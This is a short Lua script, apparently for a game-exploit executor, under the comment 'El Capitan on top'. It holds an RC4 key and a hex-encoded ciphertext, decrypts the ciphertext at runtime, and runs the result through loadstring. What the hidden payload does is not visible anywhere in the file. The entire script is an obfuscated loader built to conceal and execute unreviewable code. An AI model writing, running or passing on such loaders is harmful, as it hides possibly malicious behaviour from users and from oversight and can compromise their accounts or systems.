--[[ ⚓ El Capitan on top ]]
local k="a5be0c3e82fb71188ff56b37f48eacccfed110416cb5b03946061fafb4cfabee"
local d="29928a809538de982dd7cc1dbc3c234961bec4aecfe41e37bdefe965365dfe6ea9a1151a851a764bf2f314958ecc056f56c4483264ffd216726f62e6812cf35c79a918266bb6dca7828137c6e5a0130797b33452d76db5d75605afb263e731b10e8f42b42b5fd34a1e7c413cc0dd6575204d5d4d13649439f924275f09b1c4f8f7b58e6f421bbd1a2bcb495f4ae97f8a2efd3fb4862c6d360e36a3fc2566b6991d7f7d5027f00162115a78c04565d92e0f7157501f899aca00983cdbcc495db9d77ee398374f3ab98e184b722d69379e7320183a8cd0823b1bced4121d58495360d576c053a9115174efe06f8477adb5d3bae2d7a93929efa1fa4b5617335a714e571b0a41f26cae11ca2915c61f056d2857537eddf887acabda05953522cc87e1d2063c8d864d937847e3ed8943839fcee6e6cc6bd6cf005e6b944f8d23bd16f021f0ebc0ec70911aa672c757b6135c308382766405b9a2cc4e22c47513843be5c5667c4c5463ad39c5d2a3672fff7edfaf73d808cadbc658d5bfaf8a6cd200f309fad50ef977e7040b2a22c2a7c3df969322"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
